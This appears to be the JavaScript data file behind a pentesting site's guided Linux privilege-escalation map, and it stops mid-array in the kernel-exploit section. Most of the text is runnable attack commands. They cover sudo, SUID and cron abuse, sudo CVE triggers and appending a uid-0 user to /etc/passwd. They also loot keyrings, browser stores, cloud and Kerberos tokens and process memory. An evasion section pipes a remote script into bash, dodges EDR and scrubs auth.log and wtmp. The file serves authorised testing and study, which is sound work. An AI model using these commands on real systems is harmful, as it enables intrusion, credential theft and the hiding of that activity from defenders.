/*
  LINUX PRIVILEGE ESCALATION MAP — data for linux-privesc-map.html

  Guided, operator-first playbook (same engine as the AD / Windows maps). Breadth
  is deliberate: when you are stuck on a box, open "Out of ideas?" in the first
  stage and work the checklist — every item links to the stage that abuses it.
  Enumeration-focused; detail lives in the linked theory pages. Rendered by
  assets/js/privmap-main.js (reads window.PRIVMAP_DATA).

  Schema per technique: { id, title, desc, cmds[], outcomes[], moveTo[],
  theory{label,url}, vuln{label,url}, cve{label,id,url}, branches[] }.
*/
window.PRIVMAP_DATA = {
  meta: {
    title: "Linux Privilege Escalation — Guided Playbook",
    version: "v2",
    note: "For authorised testing and study only. Enumerate first, then follow a finding to its stage. Stuck? Open 'Out of ideas?' and work the checklist top to bottom."
  },
  palette: { slate: "#94a3b8", blue: "#3b9ee5", amber: "#f59e0b", violet: "#a78bfa", green: "#4ade80" },
  sections: [
    {
      id: "foothold", title: "Low-Privileged Shell", color: "#94a3b8", tag: "Start here",
      desc: "A shell as a normal user. Enumerate broadly first — on Linux the win is almost always a sudo rule, a SUID binary, a writable job, or a stored credential, not a kernel 0-day.",
      techniques: [
        { id: "enum-sudo", title: "sudo -l — check this first",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "The single fastest win. Any binary you may run via sudo (especially NOPASSWD) is likely a direct root shell via GTFOBins.",
          cmds: ["sudo -l", "id ; sudo -V | head -1   # note the sudo version for CVEs"],
          outcomes: [{ label: "sudo rules found", color: "#3b9ee5" }],
          moveTo: [
            { section: "sudo", note: "a NOPASSWD / allowed binary is listed" },
            { section: "evasion", note: "get quiet before you run tooling" }
          ] },
        { id: "enum-auto", title: "Automated enumeration (LinPEAS / linux-smart-enum / pspy)",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Run one broad pass, then branch from what it flags. pspy watches cron/root processes live without needing root.",
          cmds: ["./linpeas.sh -a 2>/dev/null | tee linpeas.txt", "./pspy64 -pf -i 1000   # watch for root cron/jobs"],
          outcomes: [{ label: "Findings to triage", color: "#94a3b8" }],
          moveTo: [
            { section: "suid-caps", note: "unusual SUID binaries / capabilities" },
            { section: "cron-path", note: "root cron jobs or writable PATH" },
            { section: "creds", note: "keys / passwords lying around" }
          ] },
        { id: "enum-manual", title: "Manual quick-wins (SUID, caps, writable, groups)",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          vuln: { label: "Toolkit — Linux built-ins", url: "tool-detail.html?tool=linux-builtins" },
          desc: "The handful of commands that cover most boxes. Cross-reference every SUID bin and capability against GTFOBins.",
          cmds: ["find / -perm -4000 -type f 2>/dev/null       # SUID", "getcap -r / 2>/dev/null                        # capabilities", "id                                            # docker/lxd/disk/adm groups?", "find / -writable -not -path '/proc/*' 2>/dev/null | grep -vE '^/(tmp|dev|run|sys)'"],
          outcomes: [{ label: "Quick-win surface", color: "#94a3b8" }],
          moveTo: [
            { section: "suid-caps", note: "SUID / capability hit" },
            { section: "groups", note: "member of docker / lxd / disk / adm" },
            { section: "writable", note: "a sensitive file is writable" }
          ] },
        { id: "stuck", title: "⟳ Out of ideas? run the full checklist",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "When nothing obvious lands, walk every surface in order. Each branch names the check and the stage that abuses it.",
          cmds: ["./linpeas.sh -a 2>/dev/null | tee linpeas.txt   # re-run broad, then verify each hit by hand"],
          branches: [
            { label: "1. sudo", note: "sudo -l (NOPASSWD / GTFOBins), LD_PRELOAD via env_keep, and the sudo version vs known CVEs.", cmds: ["sudo -l", "sudo -V | head -1"], outcomes: [{ label: "sudo abuse", color: "#3b9ee5" }] },
            { label: "2. SUID / SGID / capabilities", note: "find / -perm -4000; getcap -r /. Cross-reference GTFOBins; cap_setuid on an interpreter = instant root.", cmds: ["find / -perm -4000 -type f 2>/dev/null", "getcap -r / 2>/dev/null"], outcomes: [{ label: "SUID / cap", color: "#3b9ee5" }] },
            { label: "3. Cron, timers & PATH", note: "root cron/systemd-timer running a writable script, a relative command, or a wildcard you control; a writable dir early in a privileged PATH.", cmds: ["cat /etc/crontab ; ls -la /etc/cron.*", "./pspy64 -pf -i 1000"], outcomes: [{ label: "scheduled / PATH", color: "#f59e0b" }] },
            { label: "4. Writable sensitive files", note: "/etc/passwd writable, /etc/shadow readable, a writable systemd unit / sudoers.d / init script.", cmds: ["ls -la /etc/passwd /etc/shadow /etc/sudoers.d", "find /etc/systemd /lib/systemd -writable 2>/dev/null"], outcomes: [{ label: "writable file", color: "#f59e0b" }] },
            { label: "5. Dangerous group membership", note: "docker / lxd / disk / adm / sudo / shadow — each is a known route.", cmds: ["id", "getent group docker lxd disk adm"], outcomes: [{ label: "group abuse", color: "#a78bfa" }] },
            { label: "6. NFS / services / D-Bus", note: "an NFS export with no_root_squash, a writable service socket, or a vulnerable polkit/D-Bus service.", cmds: ["cat /etc/exports 2>/dev/null ; showmount -e <host>", "ss -lptn ; ls -la /run/*.sock 2>/dev/null"], outcomes: [{ label: "service / NFS", color: "#3b9ee5" }] },
            { label: "7. Stored credentials", note: "SSH keys, shell history, app/db config, .env, .git-credentials, backups, mounted shares.", cmds: ["find / \\( -name 'id_*' -o -name '*.pem' -o -name '.env' -o -name '*.kdbx' \\) 2>/dev/null", "grep -riE 'password|secret|token' /home /var/www /opt 2>/dev/null | head"], outcomes: [{ label: "credentials", color: "#a78bfa" }] },
            { label: "8. Kernel / components", note: "uname -r + distro vs PwnKit, Dirty Pipe, Looney Tunables, nf_tables, Dirty COW; also pkexec/polkit and glibc version.", cmds: ["uname -a ; cat /etc/os-release | head -2", "ls -l /usr/bin/pkexec   # SUID pkexec present?"], outcomes: [{ label: "kernel / CVE", color: "#3b9ee5" }] }
          ],
          moveTo: [
            { section: "sudo", note: "finding 1" },
            { section: "suid-caps", note: "finding 2" },
            { section: "cron-path", note: "finding 3" },
            { section: "writable", note: "finding 4" },
            { section: "groups", note: "finding 5" },
            { section: "nfs-services", note: "finding 6" },
            { section: "creds", note: "finding 7" },
            { section: "kernel", note: "finding 8" },
            { section: "evasion", note: "stay quiet while you work the list" }
          ] }
      ]
    },
    {
      id: "evasion", title: "Evasion & OPSEC", color: "#a78bfa", tag: "stay quiet",
      desc: "Blend in while you enumerate and escalate. Match the technique to how you are operating: a remote shell (reverse/bind), an interactive GUI/VNC desktop, or tools driven from Kali over a pivot. Most log/clearing steps need root — so plan quiet first, clean later.",
      techniques: [
        { id: "ev-remoteshell", title: "Remote shell — history & TTY hygiene",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "A reverse/bind shell writes to shell history and leaves a flimsy TTY. Kill history for the session and keep commands out of logs, then stabilise the TTY without spawning noisy extra processes.",
          cmds: [
            "unset HISTFILE; export HISTSIZE=0; set +o history       # no history this session",
            "export HISTCONTROL=ignorespace                          # space-prefixed cmds aren't logged",
            "ln -sf /dev/null ~/.bash_history                        # nothing persists on logout",
            "# stabilise quietly: python3 -c 'import pty;pty.spawn(\"/bin/bash\")' then stty raw -echo"
          ],
          outcomes: [{ label: "No shell trace", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "enumerate without leaving history" }] },
        { id: "ev-memory", title: "Run from memory / avoid disk",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Dropping tools to disk trips file-integrity and AV/EDR. Execute from RAM (/dev/shm or memfd) and stream payloads rather than saving them; clean up anything you must write.",
          cmds: [
            "curl -s http://<ip>/x.sh | bash            # never touches disk",
            "cp enum /dev/shm/.e && /dev/shm/.e         # tmpfs, hidden name, remove after",
            "# fileless: memfd_create + fexecve (ELF straight into RAM)"
          ],
          outcomes: [{ label: "No disk artifacts", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "run your enum from memory" }] },
        { id: "ev-av-edr", title: "Evade AV / EDR / auditd",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Check what is watching before you act — auditd, osquery, Falco, Sysmon-for-Linux or a vendor EDR. Avoid signatured tool names, rename or static-compile binaries, and keep to native tooling where you can.",
          cmds: [
            "ps -ef | grep -iE 'auditd|osquery|falco|sysmon|wazuh|edr' ; auditctl -l 2>/dev/null",
            "mv linpeas.sh .e.sh    # avoid the signatured name; or compile a static, stripped build",
            "# masquerade argv[0] / run under a plausible process name"
          ],
          outcomes: [{ label: "Below the sensors", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "proceed under cover" }] },
        { id: "ev-gui", title: "GUI / VNC desktop session",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "On a desktop (X11 / VNC / xrdp) you can read the clipboard, screenshot and drive GUI apps — but a logged-in user will notice a hijacked session. Prefer a separate display, don't move their cursor, and watch for desktop notifications/screen-lock.",
          cmds: [
            "who ; w ; loginctl   # is a real user on the desktop right now?",
            "DISPLAY=:0 import -window root /dev/shm/.s.png    # screenshot the session (ImageMagick)",
            "xdotool / xclip to read the clipboard — only when no one is watching"
          ],
          outcomes: [{ label: "Desktop access, unnoticed", color: "#a78bfa" }],
          moveTo: [{ section: "creds", note: "loot clipboard / on-screen secrets" }] },
        { id: "ev-kali", title: "From Kali — blend over the pivot",
          theory: { label: "Linux Lateral Movement & SSH", url: "theory/2026-10-15-linux-lateral-movement-and-ssh.html" },
          desc: "Driving tools from Kali, route through the foothold so traffic looks internal, keep scans slow and quiet, and use SSH cleanly — no PTY where you don't need one, and don't litter known_hosts / auth logs.",
          cmds: [
            "proxychains -q <tool>            # egress from the foothold, not Kali",
            "ssh -T -o LogLevel=QUIET -o UserKnownHostsFile=/dev/null user@<host>",
            "# pace nmap (-T2, tight port set, -Pn) through the SOCKS tunnel"
          ],
          outcomes: [{ label: "Traffic looks internal", color: "#a78bfa" }],
          moveTo: [{ section: "foothold", note: "run the op through the pivot" }] },
        { id: "ev-logs", title: "Clear traces & timestomp (root, last resort)",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "With root you can scrub auth logs and login records — but wholesale truncation is itself suspicious, and journald/remote syslog often keeps a copy. Be surgical, and log every change for clean-up.",
          cmds: [
            "# remove your lines, don't truncate the whole file:",
            "sed -i '/<attacker_ip>/d' /var/log/auth.log",
            "utmpdump /var/log/wtmp > w; sed -i '/<ip>/d' w; utmpdump -r < w > /var/log/wtmp",
            "touch -r /etc/hostname <dropped_file>    # timestomp to a plausible mtime"
          ],
          outcomes: [{ label: "Traces reduced", color: "#a78bfa" }],
          moveTo: [{ section: "root", note: "finish the objective" }] }
      ]
    },
    {
      id: "sudo", title: "Sudo Rule Abuse", color: "#3b9ee5", tag: "sudo -l",
      desc: "Misconfigured sudoers is the most common Linux privesc. A single allowed binary, a kept environment variable, or an old sudo build each reach root.",
      techniques: [
        { id: "gtfobins", title: "GTFOBins shell escape (allowed binary)",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Most binaries you can run via sudo have a documented shell escape (vi/less/awk/find/tar/python/…). Look the binary up on GTFOBins for its exact 'sudo' payload.",
          cmds: ["sudo -l                       # what may I run?", "sudo awk 'BEGIN{system(\"/bin/sh\")}'", "sudo find . -exec /bin/sh \\; -quit", "sudo vim -c ':!/bin/sh'"],
          outcomes: [{ label: "root shell", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "shell-escape yields root" }] },
        { id: "ld-preload", title: "LD_PRELOAD / LD_LIBRARY_PATH via env_keep",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "If sudoers keeps LD_PRELOAD (env_keep) or SETENV is allowed, preload a tiny shared object whose constructor runs as root.",
          cmds: ["sudo -l | grep -i env_keep", "# gcc -shared -fPIC -o /tmp/x.so x.c  (constructor spawns setuid(0) shell)", "sudo LD_PRELOAD=/tmp/x.so <allowed_binary>"],
          outcomes: [{ label: "root shell", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "preloaded code runs as root" }] },
        { id: "sudo-cve", title: "Sudo version CVEs",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Old sudo builds have direct-to-root bugs. Check sudo -V and match the branch.",
          cmds: ["sudo -V | head -1"],
          branches: [
            { label: "Baron Samedit — heap overflow (no sudo rights needed)", cve: "CVE-2021-3156", note: "Any local user on sudo < 1.9.5p2 can get root via a sudoedit argument-parsing heap overflow. Hugely reliable across distros.", cmds: ["sudoedit -s '\\' $(python3 -c 'print(\"A\"*1000)')   # crashes = likely vulnerable"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "Runas '!root' bypass", cve: "CVE-2019-14287", note: "If sudoers allows a command as '(ALL, !root)', run it as uid -1, which resolves to 0 (root).", cmds: ["sudo -u#-1 /bin/bash"], outcomes: [{ label: "root", color: "#4ade80" }] },
            { label: "sudoedit extra-file write", cve: "CVE-2023-22809", note: "On vulnerable sudo, an EDITOR/SUDO_EDITOR containing '--' lets you edit an arbitrary root-owned file (e.g. /etc/sudoers) through a sudoedit rule.", cmds: ["EDITOR='vi -- /etc/sudoers' sudoedit /the/allowed/file"], outcomes: [{ label: "root", color: "#4ade80" }] }
          ],
          moveTo: [{ section: "root", note: "the bug yields root" }] }
      ]
    },
    {
      id: "suid-caps", title: "SUID Binaries & Capabilities", color: "#3b9ee5", tag: "setuid / caps",
      desc: "A setuid-root binary runs as root for everyone; a file capability grants a specific root power. Either can be a direct shell if the binary is on GTFOBins or is an interpreter.",
      techniques: [
        { id: "suid", title: "SUID binary abuse (GTFOBins)",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Enumerate setuid-root binaries and look each up on GTFOBins for its 'SUID' payload. Custom SUID binaries are worth reversing for a hijackable call.",
          cmds: ["find / -perm -4000 -type f 2>/dev/null", "# examples (GTFOBins 'SUID'):", "/usr/bin/find . -exec /bin/sh -p \\; -quit", "install -m 4755 /bin/bash /tmp/rootbash && /tmp/rootbash -p"],
          outcomes: [{ label: "root shell", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "SUID escape -> root" }] },
        { id: "caps", title: "File capabilities",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "cap_setuid on an interpreter is an instant root shell; cap_dac_read_search reads any file; cap_sys_admin / cap_sys_ptrace are near-root.",
          cmds: ["getcap -r / 2>/dev/null", "# e.g. python with cap_setuid+ep:", "./python -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"],
          outcomes: [{ label: "root shell", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "capability -> root" }] }
      ]
    },
    {
      id: "cron-path", title: "Cron, Timers, PATH & Wildcards", color: "#f59e0b", tag: "scheduled",
      desc: "A root-run job that executes something you can influence — a writable script, a relative command, or a wildcard argument you control.",
      techniques: [
        { id: "writable-cron", title: "Writable cron / timer script",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "A root cron job or systemd timer that runs a script you can write — append a reverse shell or a SUID-bash drop and wait for the trigger. pspy reveals jobs you can't read in crontab.",
          cmds: ["cat /etc/crontab ; ls -la /etc/cron.d /etc/cron.*", "./pspy64 -pf -i 1000", "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> /path/to/writable_root_script.sh"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "the job runs your code as root" }] },
        { id: "cron-wildcard", title: "Cron wildcard injection",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "A root job that runs tar/rsync/chown/chmod with a '*' in a directory you can write lets you smuggle option-args as filenames (tar --checkpoint-action is the classic).",
          cmds: ["# root runs e.g.:  tar czf /backup.tgz *   in a writable dir", "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' > shell.sh", "touch -- '--checkpoint=1' '--checkpoint-action=exec=sh shell.sh'"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "the smuggled option runs as root" }] },
        { id: "path-relative", title: "Relative PATH hijack (cron / SUID)",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "A root script or custom SUID binary that calls a command without an absolute path resolves it against PATH — prepend a writable directory with your own binary of that name.",
          cmds: ["# strings <suid_binary> | grep -E '^(service|systemctl|cat|cp|id)$'", "echo -e '#!/bin/sh\\ncp /bin/bash /tmp/rb; chmod +s /tmp/rb' > /tmp/hijack/<cmd>", "chmod +x /tmp/hijack/<cmd> ; export PATH=/tmp/hijack:$PATH"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "your binary runs in the root context" }] }
      ]
    },
    {
      id: "writable", title: "Writable Sensitive Files", color: "#f59e0b", tag: "ACLs",
      desc: "A sensitive file a non-root user can write (or a shadow a non-root user can read) is a direct path to root.",
      techniques: [
        { id: "passwd-shadow", title: "Writable /etc/passwd or readable /etc/shadow",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "If /etc/passwd is writable, add a root-equivalent user with a known password. If /etc/shadow is readable, crack the root hash offline.",
          cmds: ["ls -la /etc/passwd /etc/shadow", "openssl passwd -1 -salt x Pass123   # -> hash", "echo 'r00t:<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd ; su r00t"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "add a uid-0 user / crack root" }] },
        { id: "service-units", title: "Writable systemd unit / init / sudoers.d",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "A writable service unit, init script, or sudoers.d file runs or authorises as root. Edit ExecStart (or drop a NOPASSWD rule) and restart/trigger it.",
          cmds: ["find /etc/systemd /lib/systemd /etc/init.d /etc/sudoers.d -writable 2>/dev/null", "# set ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' then:", "sudo systemctl daemon-reload && sudo systemctl restart <unit>   # if you can"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "the unit runs as root" }] }
      ]
    },
    {
      id: "groups", title: "Dangerous Group Membership", color: "#a78bfa", tag: "id",
      desc: "Some local groups are root-equivalent by design. Check id — membership alone is often the whole exploit.",
      techniques: [
        { id: "docker", title: "docker group",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "The docker socket is root. A member can mount the host filesystem into a container and read/write it as root.",
          cmds: ["id | grep -o docker", "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "chroot into the host as root" }] },
        { id: "lxd", title: "lxd / lxc group",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Import a tiny image, launch a privileged container, and bind-mount the host root into it.",
          cmds: ["id | grep -o lxd", "lxc init alpine r -c security.privileged=true", "lxc config device add r host disk source=/ path=/mnt/root recursive=true", "lxc start r && lxc exec r -- chroot /mnt/root sh"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "privileged container -> host root" }] },
        { id: "disk-adm", title: "disk / adm / shadow / video groups",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "disk grants raw block-device access — read any file (including /etc/shadow) or write a SUID binary with debugfs. adm reads logs (creds); shadow reads hashes.",
          cmds: ["id", "debugfs /dev/sda1       # then: cat /etc/shadow, or write a file"],
          outcomes: [{ label: "root / hashes", color: "#f59e0b" }],
          moveTo: [{ section: "root", note: "raw disk read/write -> root" }] }
      ]
    },
    {
      id: "nfs-services", title: "NFS, Services & D-Bus", color: "#3b9ee5", tag: "services",
      desc: "Host services and shares that expose a root-level primitive to a low-priv user.",
      techniques: [
        { id: "nfs", title: "NFS no_root_squash",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "An export with no_root_squash lets a client's root create root-owned files on the share — mount it from a box where you are root and plant a SUID-root shell.",
          cmds: ["cat /etc/exports 2>/dev/null ; showmount -e <target>", "# on an attacker box you control as root:", "mount -o rw,vers=3 <target>:/export /mnt && cp /bin/bash /mnt/rb && chmod +s /mnt/rb", "# back on the target, as the low-priv user:  /path/rb -p"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "run the planted SUID shell" }] },
        { id: "writable-socket", title: "Writable service socket / config",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "A world-writable unix socket of a root daemon (or a writable config it reloads) can be driven to run commands as root. The docker socket is the famous case; look for others under /run.",
          cmds: ["ss -lpn | grep -i sock ; ls -la /run/*.sock /var/run/*.sock 2>/dev/null", "find / -type s -writable 2>/dev/null"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "drive the daemon as root" }] },
        { id: "polkit-dbus", title: "polkit / D-Bus service abuse",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Beyond the PwnKit CVE, misconfigured polkit rules or a D-Bus service exposing a privileged method can create users or run commands as root (e.g. accountsservice / older systemd flows).",
          cmds: ["pkexec --version ; busctl list 2>/dev/null | grep -i -E 'account|polkit|systemd'", "# look for a polkit action allowed to your user without auth"],
          outcomes: [{ label: "root", color: "#4ade80" }],
          moveTo: [{ section: "kernel", note: "PwnKit if pkexec is SUID + vulnerable" }, { section: "root", note: "privileged method -> root" }] }
      ]
    },
    {
      id: "creds", title: "Credential Access & Looting", color: "#a78bfa", tag: "loot",
      desc: "Extract and reuse secrets for a higher-privileged account or another host — from files and history, the shadow file, keyrings/wallets and browsers, cloud/Kerberos tokens, or process memory.",
      techniques: [
        { id: "keys", title: "SSH keys, history & config files",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "Private keys, shell history, app/db configs, .env, .git-credentials, and backups routinely hold root or another user's password.",
          cmds: ["find / \\( -name 'id_*' -o -name '*.pem' -o -name '.env' -o -name '*.kdbx' \\) 2>/dev/null", "grep -riE 'password|secret|api[_-]?key|token' /home /var/www /opt /etc 2>/dev/null | head", "cat ~/.bash_history ~/.*_history 2>/dev/null"],
          outcomes: [{ label: "another account", color: "#f59e0b" }],
          moveTo: [{ section: "sudo", note: "su/ssh to the account, re-check sudo -l" }, { section: "root", note: "the account may be root" }] },
        { id: "reuse", title: "Password reuse & pivoting",
          theory: { label: "Linux Lateral Movement & SSH", url: "theory/2026-10-15-linux-lateral-movement-and-ssh.html" },
          desc: "Spray a recovered password against local accounts (su) and the root account, and reuse keys across hosts — password reuse is rampant.",
          cmds: ["for u in root $(cut -d: -f1 /etc/passwd); do echo \"$u\"; done   # candidate users", "su - <user>    # try the recovered password", "ssh -i found_key <user>@<next-host>"],
          outcomes: [{ label: "root / lateral", color: "#4ade80" }],
          moveTo: [{ section: "root", note: "reuse creds to become root" }] },
        { id: "shadow", title: "/etc/shadow — crack the hashes",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "Once you can read /etc/shadow (root, the shadow group, raw disk access, or a world-readable backup under /var/backups), combine it with /etc/passwd and crack offline — reused passwords often unlock root and other hosts.",
          cmds: ["cat /etc/shadow ; ls -l /var/backups/shadow* 2>/dev/null", "unshadow /etc/passwd /etc/shadow > hashes", "john --wordlist=rockyou.txt hashes   # auto-detects the scheme"],
          outcomes: [{ label: "cracked password", color: "#f59e0b" }, { label: "no read access", color: "#64748b" }],
          branches: [
            { label: "$6$ — sha512crypt (older default)", note: "A $6$ prefix is sha512crypt: hashcat mode 1800, or john --format=sha512crypt. Fast enough to run large wordlists against.", cmds: ["hashcat -m 1800 hashes rockyou.txt"], outcomes: [{ label: "cracked", color: "#f59e0b" }] },
            { label: "$y$ — yescrypt (modern default)", note: "Debian 11+/Ubuntu 22.04+ default to yescrypt ($y$). hashcat only cracks it via the generic plugin mode 73000 (v7.1.2+), so John the Ripper is usually the better choice — provided its libxcrypt supports yescrypt. yescrypt is deliberately slow, so lean on targeted wordlists and rules.", cmds: ["john --wordlist=rockyou.txt --rules hashes"], outcomes: [{ label: "cracked", color: "#f59e0b" }] }
          ],
          moveTo: [{ section: "sudo", note: "su to the cracked account, re-check sudo -l" }, { section: "root", note: "the cracked account may be root" }] },
        { id: "keyring", title: "Keyrings, wallets & browser creds",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "Desktop and jump-host users leave plaintext-recoverable secrets in the GNOME keyring, KDE wallet, and browser credential stores — high value on workstations and bastions.",
          cmds: ["ls -la ~/.local/share/keyrings/ ~/.local/share/kwalletd/ 2>/dev/null", "ls ~/.mozilla/firefox/*/logins.json ~/.config/google-chrome/Default/'Login Data' 2>/dev/null"],
          outcomes: [{ label: "plaintext creds", color: "#f59e0b" }],
          branches: [
            { label: "GNOME Keyring", note: "login.keyring is unlocked with the user's login password. In an unlocked desktop session, read secrets over the Secret Service (secret-tool / python-secretstorage); otherwise exfil login.keyring and crack it offline.", cmds: ["ls -la ~/.local/share/keyrings/", "secret-tool lookup <attr> <value>   # unlocked session", "# else: copy login.keyring and crack offline"], outcomes: [{ label: "secrets", color: "#f59e0b" }] },
            { label: "KDE Wallet", note: "kdewallet.kwl in ~/.local/share/kwalletd/ — convert with kwallet2john (John jumbo) and crack, or dump a running unlocked wallet.", cmds: ["kwallet2john ~/.local/share/kwalletd/kdewallet.kwl > h ; john h"], outcomes: [{ label: "secrets", color: "#f59e0b" }] },
            { label: "Firefox / Chrome", note: "Firefox: key4.db + logins.json decrypt with firefox_decrypt. Chrome on Linux encrypts 'Login Data' with a key in the keyring (historically the fixed password 'peanuts').", cmds: ["python3 firefox_decrypt.py ~/.mozilla/firefox/<profile>"], outcomes: [{ label: "saved logins", color: "#f59e0b" }] }
          ],
          moveTo: [{ section: "sudo", note: "re-check sudo -l as the recovered account" }, { section: "root", note: "a recovered password may be root's" }] },
        { id: "tokens", title: "Cloud CLI & Kerberos tokens",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "Dotfiles and ticket caches hold long-lived cloud keys and live Kerberos tickets — on DevOps boxes and domain-joined (SSSD) hosts these pivot straight into the cloud or the AD domain.",
          cmds: ["cat ~/.aws/credentials ~/.netrc ~/.git-credentials 2>/dev/null", "cat ~/.kube/config ~/.docker/config.json 2>/dev/null ; ls ~/.config/gcloud ~/.azure 2>/dev/null"],
          outcomes: [{ label: "cloud / API keys", color: "#f59e0b" }, { label: "Kerberos TGT", color: "#f59e0b" }],
          branches: [
            { label: "Cloud CLI credentials", note: "~/.aws/credentials, ~/.config/gcloud, ~/.azure, ~/.kube/config, ~/.docker/config.json, ~/.netrc, ~/.git-credentials — reuse with the matching CLI, then pivot (see the Cloud map).", cmds: ["aws sts get-caller-identity", "kubectl auth can-i --list"], outcomes: [{ label: "cloud access", color: "#4ade80" }] },
            { label: "Kerberos ccache & keytab", note: "On SSSD-joined hosts /tmp/krb5cc_* and $KRB5CCNAME hold live TGTs; /etc/krb5.keytab holds service keys. Reuse the ccache with Impacket, or extract keys with KeyTabExtract.", cmds: ["klist ; ls -l /tmp/krb5cc_* /etc/krb5.keytab", "export KRB5CCNAME=/tmp/krb5cc_<uid> ; klist", "python3 keytabextract.py /etc/krb5.keytab"], outcomes: [{ label: "domain creds", color: "#4ade80" }] }
          ],
          moveTo: [{ section: "sudo", note: "reuse tokens locally, re-check sudo -l" }, { section: "root", note: "a reused identity may be privileged" }] },
        { id: "memory", title: "Secrets in process memory",
          theory: { label: "Linux Credential Access & Looting", url: "theory/2026-10-15-linux-credential-access-and-looting.html" },
          desc: "Running display managers, SSH, sudo, and service agents keep passwords in RAM; with root or ptrace rights you can read them straight out of process memory, environment, and swap.",
          cmds: ["sudo python3 mimipenguin.py        # GDM/LightDM/SSH/sudo creds from memory", "cat /proc/<pid>/environ | tr '\\0' '\\n' | grep -iE 'pass|token|key'", "gcore <pid> ; strings core.<pid> | grep -iE 'password|secret'"],
          outcomes: [{ label: "plaintext creds", color: "#f59e0b" }, { label: "needs root / ptrace", color: "#64748b" }],
          moveTo: [{ section: "sudo", note: "re-check sudo -l with the recovered password" }, { section: "root", note: "a dumped password may be root's" }] }
      ]
    },
    {
      id: "kernel", title: "Kernel & Component Exploits", color: "#3b9ee5", tag: "CVE",
      desc: "When enumeration dries up, match the kernel, glibc, and SUID helpers to a known local-root exploit — but weigh stability and noise; a bad kernel exploit panics the box.",
      techniques: [
        { id: "kernel-cve", title: "Kernel / component CVEs",
          theory: { label: "Linux Privilege Escalation", url: "theory/2026-10-09-linux-privilege-escalation.html" },
          desc: "Fingerprint the host, then pick the most reliable applicable exploit. The branches are the high-value, widely-applicable ones.",
          cmds: ["uname -a ; cat /etc/os-release | head -2", "ls -l /usr/bin/pkexec ; ldd --version | head -1   # pkexec SUID? glibc ver?"],
          branches: [
